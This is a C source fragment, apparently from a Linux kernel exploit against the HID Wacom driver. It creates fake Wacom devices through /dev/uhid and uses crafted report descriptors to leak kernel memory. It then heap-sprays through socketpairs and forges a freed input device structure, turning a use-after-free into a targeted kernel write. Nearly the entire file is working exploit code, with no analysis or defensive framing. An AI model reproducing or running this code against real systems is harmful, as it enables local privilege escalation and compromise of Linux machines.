/* UAF fixed-write primitive, shared copy from wtest.c */
#define WACOM_VID 0x056a
#define PHYS_COMMON "uhidpair/99"
#define NAME_TOUCH "wacom-pair-touch"
#define NAME_PAD "wacom-pair-pad"
static long now_ms(void);
static int uhid_open(void);
static int uhid_create(int fd, const char *name, const char *phys,
                       unsigned pid, const unsigned char *rdesc, size_t rlen);
static int uhid_destroy(int fd);
static int uhid_input2(int fd, int inrange);
static int pump_until_start(int fd, long deadline_ms);
static int pump_drain(int fd, long deadline_ms);
#define NAME_ANCHOR "wacom-anchor"
#define MAXEV 256

static size_t gen_rdesc(unsigned index, unsigned char *out) {
    static const unsigned char tpl[] = {
        0x05, 0x0d, 0x09, 0x02, 0xa1, 0x01,
        0x05, 0x0d, 0x09, 0x20, 0xa1, 0x00,
        0x85, 0x01,
        0x05, 0x0d, 0x09, 0x32, 0x15, 0x00, 0x25, 0x01,
        0x75, 0x08, 0x95, 0x01, 0x81, 0x02,
        0x05, 0x0d, 0x1a, 0x00, 0x01,
        0x2a, 0x00, 0x00,
        0x09, 0x5b,
        0x15, 0x00, 0x27, 0xff, 0xff, 0xff, 0x7f,
        0x75, 0x20, 0x95, 0x01, 0x81, 0x02,
        0xc0, 0xc0
    };
    unsigned usage_max = 0x0100 + index - 1;
    memcpy(out, tpl, sizeof(tpl));
    for (size_t i = 0; i + 2 < sizeof(tpl); i++) {
        if (out[i] == 0x2a && out[i + 3] == 0x09 && out[i + 4] == 0x5b) {
            out[i + 1] = usage_max & 0xff;
            out[i + 2] = usage_max >> 8;
            break;
        }
    }
    return sizeof(tpl);
}

static int list_events(char names[MAXEV][16]) {
    DIR *d = opendir("/dev/input");
    int n = 0;
    struct dirent *e;
    if (!d)
        return 0;
    while ((e = readdir(d)) && n < MAXEV) {
        if (strncmp(e->d_name, "event", 5) == 0)
            snprintf(names[n++], 16, "%s", e->d_name);
    }
    closedir(d);
    return n;
}

static int find_new_event(char old[MAXEV][16], int nold, char *out, size_t outsz,
                          long timeout_ms) {
    long dl = now_ms() + timeout_ms;
    while (now_ms() < dl) {
        char cur[MAXEV][16];
        int n = list_events(cur);
        for (int i = 0; i < n; i++) {
            int seen = 0;
            for (int j = 0; j < nold; j++)
                if (!strcmp(cur[i], old[j])) { seen = 1; break; }
            if (!seen) {
                snprintf(out, outsz, "/dev/input/%s", cur[i]);
                return 0;
            }
        }
        usleep(10000);
    }
    return -1;
}

static int read_msc_serial(int evfd, unsigned *val, long timeout_ms) {
    struct input_event ev;
    long dl = now_ms() + timeout_ms;
    while (now_ms() < dl) {
        ssize_t n = read(evfd, &ev, sizeof(ev));
        if (n == (ssize_t)sizeof(ev)) {
            if (ev.type == EV_MSC && ev.code == MSC_SERIAL) {
                *val = (unsigned)ev.value;
                return 0;
            }
        } else {
            usleep(5000);
        }
    }
    return -1;
}

static int leak_word(unsigned index, unsigned *val) {
    unsigned char rdesc[64];
    char old[MAXEV][16], node[32];
    int nold = list_events(old);
    int fd = -1, evfd = -1, rc = -1;
    size_t rlen = gen_rdesc(index, rdesc);

    fd = uhid_open();
    if (fd < 0)
        return -1;
    if (uhid_create(fd, NAME_ANCHOR, NULL, 0x2200 + index, rdesc, rlen) < 0)
        goto out;
    if (find_new_event(old, nold, node, sizeof(node), 3000) < 0) {
        printf("[-] no evdev node for index %u\n", index);
        goto out;
    }
    evfd = open(node, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (evfd < 0)
        goto out;
    if (!pump_until_start(fd, now_ms() + 3000)) {
        printf("[-] probe did not start (index %u)\n", index);
        goto out;
    }
    pump_drain(fd, now_ms() + 500);
    {
        struct input_event ev;
        while (read(evfd, &ev, sizeof(ev)) == (ssize_t)sizeof(ev))
            ;
    }
    if (uhid_input2(fd, 1) < 0)
        goto out;
    if (read_msc_serial(evfd, val, 800) < 0) {
        printf("[-] no MSC_SERIAL for index %u\n", index);
        goto out;
    }
    rc = 0;
out:
    if (evfd >= 0) close(evfd);
    if (fd >= 0) { uhid_destroy(fd); close(fd); }
    return rc;
}


static int pump_drain(int fd, long deadline_ms) {
    struct uhid_event ev, rep;
    int idle = 0;
    while (now_ms() < deadline_ms) {
        ssize_t n = read(fd, &ev, sizeof(ev));
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            if (++idle >= 2)
                return 0;
            usleep(10000);
            continue;
        }
        idle = 0;
        if (n <= 0)
            continue;
        if (ev.type == UHID_GET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_GET_REPORT_REPLY;
            rep.u.get_report_reply.id = ev.u.get_report.id;
            write(fd, &rep, sizeof(rep));
        } else if (ev.type == UHID_SET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_SET_REPORT_REPLY;
            rep.u.set_report_reply.id = ev.u.set_report.id;
            write(fd, &rep, sizeof(rep));
        }
    }
    return -1;
}

/* Pen descriptor whose ToolSerial usage array index maps to
 * uhid_device + 0x50 + 4*index (6.18). */
static int uhid_input2(int fd, int inrange) {
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = 6;
    ev.u.input2.data[0] = 0x01;
    ev.u.input2.data[1] = inrange ? 1 : 0;
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}


#define DEV_EVBIT 0x28UL
#define DEV_SWBIT 0xc8UL
#define DEV_SW 0x1c0UL
#define DEV_NUM_VALS 0x5e8UL
#define DEV_MAX_VALS 0x5ecUL
#define DEV_VALS 0x5f0UL

#define SPRAY_LEN 1664UL
#define SPRAY_PAIRS 24

static int spray_fd[SPRAY_PAIRS][2];


static int uhid_open(void) {
    int fd = open("/dev/uhid", O_RDWR | O_CLOEXEC | O_NONBLOCK);
    if (fd < 0) perror("open /dev/uhid");
    return fd;
}

static int uhid_create(int fd, const char *name, const char *phys,
                       unsigned pid, const unsigned char *rdesc, size_t rlen) {
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_CREATE2;
    strncpy((char *)ev.u.create2.name, name, sizeof(ev.u.create2.name) - 1);
    if (phys)
        strncpy((char *)ev.u.create2.phys, phys, sizeof(ev.u.create2.phys) - 1);
    strncpy((char *)ev.u.create2.uniq, name, sizeof(ev.u.create2.uniq) - 1);
    memcpy(ev.u.create2.rd_data, rdesc, rlen);
    ev.u.create2.rd_size = rlen;
    ev.u.create2.bus = BUS_USB;
    ev.u.create2.vendor = WACOM_VID;
    ev.u.create2.product = pid;
    if (write(fd, &ev, sizeof(ev)) < 0) {
        perror("UHID_CREATE2");
        return -1;
    }
    return 0;
}

static int uhid_destroy(int fd) {
    struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_DESTROY;
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}


static int uhid_input_raw(int fd, const unsigned char *data, size_t n) {
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = n;
    memcpy(ev.u.input2.data, data, n);
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

static int pump_until_start(int fd, long deadline_ms) {
    struct uhid_event ev, rep;
    while (now_ms() < deadline_ms) {
        ssize_t n = read(fd, &ev, sizeof(ev));
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            usleep(5000);
            continue;
        }
        if (n <= 0)
            continue;
        if (ev.type == UHID_START)
            return 1;
        if (ev.type == UHID_GET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_GET_REPORT_REPLY;
            rep.u.get_report_reply.id = ev.u.get_report.id;
            write(fd, &rep, sizeof(rep));
        } else if (ev.type == UHID_SET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_SET_REPORT_REPLY;
            rep.u.set_report_reply.id = ev.u.set_report.id;
            write(fd, &rep, sizeof(rep));
        }
    }
    return 0;
}


static int spray_setup(void) {
    for (int p = 0; p < SPRAY_PAIRS; p++) {
        int rcv = 1 << 20;
        spray_fd[p][0] = spray_fd[p][1] = -1;
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, spray_fd[p]) < 0) {
            perror("socketpair");
            return -1;
        }
        for (int e = 0; e < 2; e++)
            setsockopt(spray_fd[p][e], SOL_SOCKET, SO_RCVBUF, &rcv, sizeof(rcv));
        setsockopt(spray_fd[p][0], SOL_SOCKET, SO_SNDBUF, &rcv, sizeof(rcv));
    }
    return 0;
}

static int spray_fire(long n, const unsigned char *buf) {
    for (long i = 0; i < n; i++) {
        int p = (int)(i % SPRAY_PAIRS);
        if (write(spray_fd[p][0], buf, SPRAY_LEN) != (ssize_t)SPRAY_LEN)
            return -1;
    }
    return 0;
}

static int spray_spread(long n, long ms, const unsigned char *buf) {
    long step = n / 8;
    if (step <= 0)
        return spray_fire(n, buf);
    for (long k = 0; k < n; k += step) {
        long cnt = n - k < step ? n - k : step;
        if (spray_fire(cnt, buf) < 0)
            return -1;
        if (ms > 0)
            usleep((useconds_t)(ms * 1000 / 8));
    }
    return 0;
}

static void spray_release(void) {
    for (int p = 0; p < SPRAY_PAIRS; p++) {
        if (spray_fd[p][0] >= 0) {
            close(spray_fd[p][0]);
            close(spray_fd[p][1]);
            spray_fd[p][0] = spray_fd[p][1] = -1;
        }
    }
}


static const unsigned char rdesc_touch[] = {
    0x05, 0x0d, 0x09, 0x04, 0xa1, 0x01, 0x85, 0x01,
    0x05, 0x0d, 0x09, 0x22, 0xa1, 0x00,
    0x09, 0x42, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x09, 0x32, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x05, 0x01, 0x09, 0x30,
    0x16, 0x01, 0x00, 0x26, 0xff, 0x7f,
    0x75, 0x10, 0x95, 0x01, 0x81, 0x02,
    0x09, 0x31, 0x26, 0xff, 0x7f, 0x75, 0x10, 0x95, 0x01, 0x81, 0x02,
    0xc0,
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x00,
    0x06, 0x0d, 0xff, 0x0a, 0x81, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0
};

static const unsigned char rdesc_pad[] = {
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x01, 0x85, 0x02,
    0x05, 0x0d, 0x09, 0x20, 0xa1, 0x02,
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x00,
    0x06, 0x0d, 0xff, 0x0a, 0x86, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x06, 0x0d, 0xff, 0x0a, 0x54, 0x04,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0, 0xc0
};

static void build_direct_uaf(unsigned char *buf, size_t len,
                             unsigned long long vals_target, int syn_zero) {
    unsigned long long evbit = syn_zero ? 0x21ULL : 0x20ULL;
    unsigned long long swbit = 1UL << 14;
    unsigned long long sw_state = 1UL << 14;
    unsigned num_vals = 0;
    unsigned max_vals = 0x1000;

    memset(buf, 0, len);
    memcpy(buf + DEV_EVBIT, &evbit, 8);
    memcpy(buf + DEV_SWBIT, &swbit, 8);
    if (!syn_zero)
        memcpy(buf + DEV_SW, &sw_state, 8);
    memcpy(buf + DEV_NUM_VALS, &num_vals, 4);
    memcpy(buf + DEV_MAX_VALS, &max_vals, 4);
    memcpy(buf + DEV_VALS, &vals_target, 8);
}

static int pair_create(int *out_t, int *out_p) {
    int fd_t = uhid_open(), fd_p = uhid_open();
    if (fd_t < 0 || fd_p < 0) {
        if (fd_t >= 0) close(fd_t);
        if (fd_p >= 0) close(fd_p);
        return -1;
    }
    if (uhid_create(fd_t, NAME_TOUCH, PHYS_COMMON, 0x1101, rdesc_touch,
                    sizeof(rdesc_touch)) < 0 ||
        uhid_create(fd_p, NAME_PAD, PHYS_COMMON, 0x1102, rdesc_pad,
                    sizeof(rdesc_pad)) < 0) {
        uhid_destroy(fd_t);
        uhid_destroy(fd_p);
        close(fd_t);
        close(fd_p);
        return -1;
    }
    {
        long t0 = now_ms();
        pump_until_start(fd_t, t0 + 1500);
        pump_until_start(fd_p, t0 + 1500);
    }
    *out_t = fd_t;
    *out_p = fd_p;
    return 0;
}


static int uaf_write_once(unsigned long long target, long spray_n, int syn_zero) {
    unsigned char *spray_buf = malloc(SPRAY_LEN);
    int fd_t = -1, fd_p = -1;
    int rc = -1;

    if (!spray_buf || spray_setup() < 0) {
        free(spray_buf);
        return -1;
    }
    if (pair_create(&fd_t, &fd_p) < 0)
        goto out;
    uhid_destroy(fd_t);
    build_direct_uaf(spray_buf, SPRAY_LEN, target, syn_zero);
    spray_fire(spray_n, spray_buf);
    {
        unsigned char rep[2] = { 0x02, 0x02 };
        uhid_input_raw(fd_p, rep, sizeof(rep));
    }
    usleep(40000);
    rc = 0;
out:
    if (fd_p >= 0) { uhid_destroy(fd_p); close(fd_p); }
    if (fd_t >= 0) { uhid_destroy(fd_t); close(fd_t); }
    spray_release();
    free(spray_buf);
    return rc;
}

